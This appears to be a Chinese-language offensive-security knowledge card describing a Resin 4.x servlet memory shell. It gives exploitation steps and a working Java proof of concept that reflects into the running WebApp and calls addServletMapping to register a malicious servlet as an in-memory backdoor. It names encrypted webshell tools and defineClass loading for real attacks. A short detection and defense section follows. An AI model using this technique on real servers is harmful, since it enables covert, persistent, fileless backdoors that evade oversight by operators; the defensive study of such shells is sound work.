---
id: web-java-component-resin-servlet-memshell-webapp-addservletmapping
title: Resin 4.x Servlet 内存马：反射 WebApp.addServletMapping 动态注册恶意 Servlet
type: scenario
domain: web
path: web/java/component
technique: resin-webapp-addservletmapping-servlet-memshell
aliases:
- Resin Servlet 内存马
- addServletMapping 内存马
- ServletMapping 注入
- Resin 动态注册 Servlet
- com.caucho.server.webapp.WebApp
- Resin 内存马 Servlet
tags:
- java
- resin
- caucho
- memshell
- servlet
- addservletmapping
- webapp
- persistence
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V803
  verified_at: '2026-11-15T06:20:58+08:00'
  notes: 已对照原文与全部18张图片核对：图04/05/06 ServletInvocation.getContextRequest() 反射取 request、图08/10 WebApp extends ServletContextImpl 可强转、图16/17 _servletManager._servletNamesMap 中 /inject -> ServletMapping[url-pattern=/inject, name=Hello]、图18 Resin Servlet Inject Success!! 均与卡一致；ServletMapping addURLPattern/setServletName/setServletClass + webApp.addServletMapping 与原文 POC 一致。--force dedup_review 复核成立：既有 Resin Filter 卡是 FilterMapping/addFilterMapping 注册链（其变体仅一句提到可注册 Servlet 但无细节），本卡是 ServletMapping/addServletMapping 独立链，库内 Tomcat/Jetty 也按 Filter 与 Servlet 内存马分卡，不属同一链。原文环境 Resin 4.0.58 仅为目标环境版本、未声明受影响区间，affected_versions 留空正确；未实际复现。
---

## 一句话结论

在 Resin 4.x 上已有 JVM 代码执行后，通过 `ServletInvocation.getContextRequest()` 取到当前 `WebApp`，构造 `ServletMapping`（`addURLPattern`、`setServletName`、`setServletClass`）并调用 `webApp.addServletMapping()`，即可在内存中注册恶意 Servlet；访问映射路径就进入后门，不写 `web.xml`，容器存活期间一直有效。

## 原理

- **WebApp 可达**：Resin 的 `com.caucho.server.dispatch.ServletInvocation.getContextRequest()` 从当前请求线程取出 `ServletRequest`；对其调用 `getWebApp()` 反射得到 `com.caucho.server.webapp.WebApp`。`WebApp` 继承 `ServletContextImpl` 并实现 `ServletContext`，可强转使用。
- **运行期 Servlet 映射表**：`WebApp` 内部由 `_servletManager` 管理映射，`_servletNamesMap` 以 URL pattern 为键保存 `ServletMapping`（调试可见 `"/inject" -> ServletMapping[url-pattern=/inject, name=Hello]`）；`ServletMapping` 提供 `addURLPattern(String)`、`setServletName(String)`、`setServletClass(String)`。
- **动态注册**：调用 `webApp.addServletMapping(servletMapping)` 把新映射加入运行期表，无需修改或重新部署 `web.xml`。注册后请求匹配的 URL 会直接进入该 Servlet 的 `service/doGet`。
- **恶意类来源**：Servlet 类可先用 `Thread.currentThread().getContextClassLoader().loadClass(...)` 载入（调试方便），实战中用 `ClassLoader.defineClass` 反射把内存中的 class 字节码定义到 JVM，再取类名设置到 `ServletMapping`；Resin 实例化时直接使用已定义类，无需磁盘文件。
- **与 Filter 内存马的差异**：Servlet 映射按 URL 精确/前缀匹配直接调用 Servlet，Filter 走过滤器链；两者可互为补充，Servlet 内存马更贴近普通业务接口，检测时需查看 WebApp 的 `_servletNamesMap`。
- **持久性**：映射只存在内存，容器重启即消失；不产生落地文件，但对 WebApp 内部结构做堆转储/反射遍历可以发现。

## 触发条件

- 目标为 Resin 4.x，攻击者已获得 JVM 内代码执行（反序列化、表达式注入、JSP webshell 等）。
- 当前线程可访问 `ServletInvocation.getContextRequest()`（请求线程内注入）。
- JDK 允许反射 `ClassLoader.defineClass`（JDK 8 常见可用），或有已加载的恶意类可用。
- 目标无 RASP/安全管理器阻断动态 Servlet 注册。

## 利用步骤

1. 准备恶意 Servlet 类：实现 `HttpServlet`，在 `doGet/doService` 中执行命令或充当加密通道（冰蝎/哥斯拉 Servlet 马），编译为 class 并 Base64 备用。
2. 在请求线程内反射取 request：`Thread.currentThread().getContextClassLoader().loadClass("com.caucho.server.dispatch.ServletInvocation").getMethod("getContextRequest").invoke(null)`。
3. 取 WebApp：`(WebApp) request.getClass().getMethod("getWebApp").invoke(request)`。
4. 定义/加载恶意类：调试可用 `loadClass("com.test.Evil")`；实战用 `ClassLoader.defineClass` 把字节码定义进 JVM，取得类名。
5. 构造并注册映射：`new ServletMapping()`，`addURLPattern("/servlet")`，`setServletName("ServletShell")`，`setServletClass(类名)`，调用 `webApp.addServletMapping(servletMapping)`。
6. 访问 `http://target/应用前缀/servlet`，确认进入恶意 Servlet（原文页面返回 `Resin Servlet Inject Success!!`）。

## PoC

```java
public class TestServlet extends HttpServlet {
    @Override
    protected void doGet(HttpServletRequest req, HttpServletResponse res) throws IOException {
        String servletname = "ServletShell";
        String url = "/servlet";
        Class clazz;
        try {
            ServletRequest request = (ServletRequest) Thread.currentThread().getContextClassLoader()
                    .loadClass("com.caucho.server.dispatch.ServletInvocation")
                    .getMethod("getContextRequest").invoke(null);
            WebApp webApp = (WebApp) request.getClass().getMethod("getWebApp").invoke(request);
            ServletMapping servletMapping = new ServletMapping();
            servletMapping.addURLPattern(url);
            servletMapping.setServletName(servletname);
            clazz = Thread.currentThread().getContextClassLoader().loadClass("com.test.Evil"); // 实战换成 defineClass 加载字节码
            servletMapping.setServletClass(clazz.getName());
            webApp.addServletMapping(servletMapping);
            res.getWriter().write("Resin Servlet Inject Success!!");
        } catch (Exception ignored) {
        }
    }
}
```

访问 `http://target/resin/servlet` 后，映射进入 `ServletShell`；原文调试环境为 Resin 4.0.58。

## 变体与关联

- Resin Filter 内存马（`webApp.addFilterMapping` 或直写 `_filterMap/_filters/_instances`）见 [[web-java-component-resin-filter-memshell-webapp-addfiltermapping]]、[[web-java-component-resin-filter-memshell-internal-maps]]；本卡是其 Servlet 映射版本。
- 其他容器的 Servlet 内存马：Tomcat `StandardContext` 见 [[web-java-component-tomcat-standardcontext-servlet-memshell]]；Jetty 见 [[web-java-component-jetty9-servlethandler-servlet-memshell]]。
- 类载入方式与通用内存马载入器可参考 [[web-java-classloader-memshell-webapp-loader-selection]]；Resin 请求对象获取细节见 [[web-java-component-resin-request-response-echo-threadlocals-servletinvocation-tcpsocketlink]]。
- 若注入点只能写 JSP，可先落地 JSP 触发一次注册，再由 Servlet 内存马接管后续请求。

## 检测与防御

- 检测：对 Resin 进程做堆转储/反射遍历，检查 `WebApp._servletManager._servletNamesMap` 是否出现非 `web.xml`/注解定义的 ServletMapping（未知 URL pattern、类名不在部署包内）。
- 检测：访问日志中出现新出现的、由非常规业务路径进入的 Servlet 请求；JVM 中出现由 `defineClass` 动态定义、无对应磁盘 class 的 Servlet 类。
- 检测：RASP/内存马扫描器监控 `addServletMapping`、`defineClass`、`ServletInvocation` 反射调用。
- 防御：Web 容器以最小权限运行；部署不可变，定期重启/滚动发布清除内存马；对反序列化/表达式注入入口做修复，避免攻击者获得 JVM 执行；启用 RASP 与类加载审计。
